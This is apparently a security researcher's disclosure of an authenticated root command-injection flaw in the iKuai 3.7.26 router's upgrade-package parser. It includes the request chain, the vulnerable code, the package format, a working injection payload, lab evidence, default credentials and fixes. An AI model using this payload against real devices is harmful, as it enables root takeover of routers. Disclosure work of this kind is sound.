# iKuai 3.7.26 — upgrade package JSON injection RCE (CAN-2026-2044057)

**MITRE CAN:** CAN-2026-2044057
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# iKuai 路由系统 3.7.26 升级包 header JSON 注入 → root 命令执行（CWE-78）

- **产品**：iKuai 路由系统（iKuai8）免费版 x86_64
- **版本**：3.7.26 Build202609111743（system_ver=3.7.26, build_date=202609111743）
- **类型**：认证后（admin）命令注入 → root 执行；**绕过框架层全局字符黑名单**
- **CWE-78** / **CVSS 3.1：7.2**（AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H）
- **发现日期**：2026-11-19（凌晨）
- **状态**：运行时实证（三态差分），厂商未通知前不公开

---

## 1. 一句话

升级包"文件头 + 头内 JSON"完全由攻击者构造；解析后脚本用
`print(k.."=".."\""..v.."\"")` 把 JSON 的 **key/value 原文（不转义）**写成
`/tmp/iktmp/upgrade/fileinfo`，随后 `__show_fileinfo()` 以 root 身份
`. $UPDATE_DIR/fileinfo` 直接 source 该文件 → 值里的 `"` 闭合引号、`;` 断句，
注入任意命令。

## 2. 完整链路

```
POST /Action/upload                      # 任意二进制，multipart 字段名即文件名
POST /Action/call                        # {"func_name":"upgrade","action":"parse_file","param":{"filename":"x.bin"}}
   └─ /etc/ikcommon/upgrade.sh  __parse_file()
        ├─ headlen = hexdump -n4  # 4 字节大端长度
        ├─ 固定 gzip 头 \x1f\x8b\x08\x00\x6f\x9b\x4b\x59\x02\x03 + 文件[4:4+headlen]
        ├─ gunzip → header_info.json         # 攻击者完全可控
        ├─ json_decode_file firmware_head …  # 键白名单 [A-Za-z0-9_]、值禁单引号（仅此两点）
        ├─ UPGRADE_FIRMWARE[firmwareid] 存在性校验（20001/20005/20006/本机 FIRMWAREID）
        ├─ 体积/md5/sha256 校验（全部可由攻击者自算自填）
        └─ lua -e '... do print(k.."=".."\""..v.."\"") end' > $UPDATE_DIR/fileinfo
                                        # ★ key 和 value 均不转义
POST /Action/call                        # {"func_name":"upgrade","action":"show","param":{"TYPE":"fileinfo"}}
   └─ __show_fileinfo()
        └─ . $UPDATE_DIR/fileinfo        # ★ root source，注入命令执行
```

## 3. 漏洞代码（从运行内存 carve 出的原文）

`/etc/ikcommon/upgrade.sh`（全文见 `code___parse_file.head.txt`、`code___parse_file.fileinfo.txt`）：

```sh
__parse_file()
{
	local srcfile="$1"
	...
	headlen=$(printf "%u" 0x$(hexdump -v  -n 4 $srcfile -e '4/1 "%02x"'))
	...
	printf "\x1f\x8b\x08\x00\x6f\x9b\x4b\x59\x02\x03" > $UPDATE_DIR/header.bin
	dd if=$srcfile bs=1 skip=4 count=$headlen >> $UPDATE_DIR/header.bin 2>/dev/null
	gunzip < $UPDATE_DIR/header.bin > $UPDATE_DIR/header_info.json
	if ! json_decode_file firmware_head $UPDATE_DIR/header_info.json >/dev/null 2>&1 ;then
		Iecho i18n_upgrade_unknown_file
		eval $return_error
	fi
	...
	lua -e 'cjson = require "cjson" f=io.open("'$UPDATE_DIR/header_info.json'") for k,v in pairs(cjson.decode(f:read("*a"))) do print(k.."=".."\""..v.."\"") end' >$UPDATE_DIR/fileinfo
```

```sh
__show_fileinfo()
{
	local fileinfo="{}"
	if [ -f "$UPDATE_DIR/fileinfo" ];then
		if . $UPDATE_DIR/fileinfo >/dev/null 2>&1 ;then
			...
```

注意：`json_decode_file`（见 `code_json_decode_file.txt`）已经做过一次加固
（键 `^[A-Za-z0-9_]+$`、值含单引号则跳过），但**它加固的是变量赋值路径，
`fileinfo` 生成路径是另一段独立的 lua 内联代码，完全未加固**——典型的
"修一处漏一处"。

## 4. 升级包格式（逆向结论）

```
+0x00  4 字节   headlen（大端）
+0x04  N 字节   raw deflate 流（zlib compressobj(9, DEFLATED, -15)）
+0x04+N 4 字节  crc32(json) 小端
+0x08+N 4 字节  len(json)   小端
        其中 N = headlen-8
+4+headlen      body（任意；长度/md5/sha256 需与 JSON 字段一致）
```

`header_info.json` 必须含键（**不带 `firmware_head_` 前缀**——前缀由
`json_decode_file firmware_head` 自动加）：

```json
{"firmwareid":"20001","md5":"<body md5>","sha256":"<body sha256 前32字符>",
 "length":"<body 长度>","version":"3.7.26","p":"\";id>/usr/ikuai/www/pwn.txt;#\""}
```

- `firmwareid=20001` → `UPGRADE_FIRMWARE[20001]="__upgrade_dpi"`（映射见 `code_UPGRADE_FIRMWARE.txt`）
- sha256 校验只比较前 32 个字符
- 值不能含单引号 `'`（会被 json_decode_file 跳过），用双引号闭合并 `;` 断句即可

## 5. 运行时实证（三态差分，2026-11-19 00:36 UTC 于本地 QEMU 靶机）

| 状态 | 操作 | 观测 |
|---|---|---|
| S0 基线 | GET /m_7c41d2.txt | **404** |
| S1 干净包 | clean_file → upload(合法无注入) → parse_file → show | parse=Success，marker **仍 404** |
| S2 注入包 | clean_file → upload(注入 header) → parse_file → show | parse=Success，marker **200** |

S2 拿到的 marker 内容：

```
uid=0(root) gid=0(root) groups=0(root)
Linux iKuai 5.10.194 #0 SMP Mon Dec 13 10:43:05 2021 x86_64 GNU/Linux
drwxrwxr-x    8 root     root          1024 Nov 18 23:36 /usr/ikuai/www
Wed Nov 18 23:36:08 UTC 2026
```

原始请求/响应逐条见 `evidence_20261119.txt`。

## 6. 影响

- 任何能登录 Web 后台的账号（默认出厂 admin/admin，iKuai 只有 admin 角色）→ **root 命令执行**
- 绕过框架层针对 HTTP 参数的全局字符黑名单（`;`/`|`/空格直接在参数里会被 10013 拒绝），
  因为载荷藏在二进制升级包的压缩 JSON 里
- 可写 `/usr/ikuai/www`（web 根）→ 可直接落地 webshell / 覆盖页面
- 结合默认口令 → 未改密的设备等效未授权 RCE

## 7. 修复建议

1. `fileinfo` 生成改为转义：`printf '%s="%s"\n' "$k" "$(escape "$v")"`，或改用 `json_output` 白名单字段重建（已有的 `length/md5sum/sha256sum/firmware_type` 就是白名单式写入）
2. `fileinfo` 用 `.` source 前校验内容格式（只允许 `^[A-Za-z0-9_]+="[^"$`;&|]*"$`）
3. 升级包对"非官方签名"一律拒绝（当前校验全在包内自洽，无签名信任根）

## 8. 文件清单

- `poc_ikuai_upgrade_rce.py` — 纯标准库 PoC（`--authorized` 守卫，`--verify manual`）
- `fw_inj4.bin` — 本次实证用的注入升级包（212 字节）
- `evidence_20261119.txt` — 三态差分完整回显
- `code___parse_file.head.txt` / `code___parse_file.fileinfo.txt` — `__parse_file` 原文
- `code_json_decode_file.txt` — `json_decode_file` 原文（对照其加固点）
- `code_UPGRADE_FIRMWARE.txt` — firmwareid 映射表
```

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 — 升级包 header JSON 注入 → root RCE — 运行时证据
================================================================================
采集时间：2026-11-19 00:36 UTC（本地 QEMU 靶机，非第三方资产）
靶机：http://192.168.215.2:19080  (guest: iKuai 3.7.26 Build202609111743, x86_64)
账号：admin/admin（出厂默认 md5=21232f297a57a5a743894a0e4a801fc3）
版本核对：POST /Action/call {"func_name":"upgrade","action":"show","param":{"TYPE":"data"}}
  -> {"system_ver":"3.7.26","build_date":"202609111743","bootguide":"hd",...}

===== 三态差分（同一会话，一次性 marker m_7c41d2.txt）=====

--- S0 基线：marker 不存在 ---
GET /m_7c41d2.txt
404 <html><head><title>404 Not Found</title></head>...Nginx...

--- S1 干净包（无注入，格式合法）---
POST /Action/call {"func_name":"upgrade","action":"clean_file","param":{}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/upload  (multipart field=v3.bin, 131 字节合法固件)
  -> {"Result":10000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"parse_file","param":{"filename":"v3.bin"}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"show","param":{"TYPE":"fileinfo"}}
  -> {"Result":30000,"ErrMsg":"Success","Data":{"fileinfo":{
       "firmware_type":2,"firmwarename":"","version":"3.7.26","length":131,
       "timestamp":0,"md5sum":"06d3037c2e4312e0a827cab1bd37e1f5",
       "sha256sum":"e5b5267f9eafdb706100da046c435e88c59622e5b45766f3ebcb63b387efd8b8"}}}
GET /m_7c41d2.txt
404 <html>...Nginx...</html>          <-- 干净包不产生任何执行

--- S2 注入包（fw_inj4.bin, 212 字节）---
POST /Action/call clean_file  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/upload (field=v4.bin) -> {"Result":10000,"ErrMsg":"Success"}
POST /Action/call parse_file {"filename":"v4.bin"}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call show {"TYPE":"fileinfo"}
  -> {"Result":30000,"ErrMsg":"Success","Data":{"fileinfo":{
       "firmware_type":2,"firmwarename":"","version":"3.7.26","length":212,
       "timestamp":0,"md5sum":"c9d7f0493a7272b079184f191cd73ba9",
       "sha256sum":"823097adab208bbe15e2a32b6038309f88975925f9ea1fc2d49b83e36abc08ce"}}}
GET /m_7c41d2.txt
200 uid=0(root) gid=0(root) groups=0(root)
    Linux iKuai 5.10.194 #0 SMP Mon Dec 13 10:43:05 2021 x86_64 GNU/Linux
    drwxrwxr-x    8 root     root          1024 Nov 18 23:36 /usr/ikuai/www
    Wed Nov 18 23:36:08 UTC 2026

--- 另一次独立验证（早前一轮，marker=pwn.txt）---
GET /pwn.txt -> 200 uid=0(root) gid=0(root) groups=0(root)

===== 注入包构造参数 =====
header_info.json（gunzip 后原文）：
{"firmwareid":"20001","md5":"761227800aa98d0849c755c66994d15d",
 "sha256":"5bdd442463a30c426267279776d40083","length":"8",
 "version":"3.7.26",
 "p":"\";(id;uname -a;cat /etc/ikuai/version 2>/dev/null;ls -ld /usr/ikuai/www;date)>/usr/ikuai/www/m_7c41d2.txt;#\""}
body: "BODYDATA" (8 字节)
文件布局：[4B BE headlen=200][raw deflate][4B LE crc32][4B LE jsonlen][body]
sha256 只比较前 32 字符；md5/length 与 body 自洽。

===== 关键代码（RAM carve, 靶机运行态）=====
生成 fileinfo（未转义）：
  lua -e 'cjson = require "cjson" f=io.open("'$UPDATE_DIR/header_info.json'") for k,v in pairs(cjson.decode(f:read("*a"))) do print(k.."=".."\""..v.."\"") end' >$UPDATE_DIR/fileinfo
触发 source（root）：
  __show_fileinfo() { ... if . $UPDATE_DIR/fileinfo >/dev/null 2>&1 ;then ... }

===== 网络层守卫对照（为什么必须走升级包）=====
同参数直接注入（如 simple_qos）会被框架全局黑名单拦截：
  POST /Action/call {"func_name":"simple_qos","action":"add","param":{...,"ip_addr":"1.1.1.1;id"}}
  -> {"Result":10013,"ErrMsg":"Invalid characters"}
升级包路径的载荷位于压缩二进制中，不经过参数检查。
```
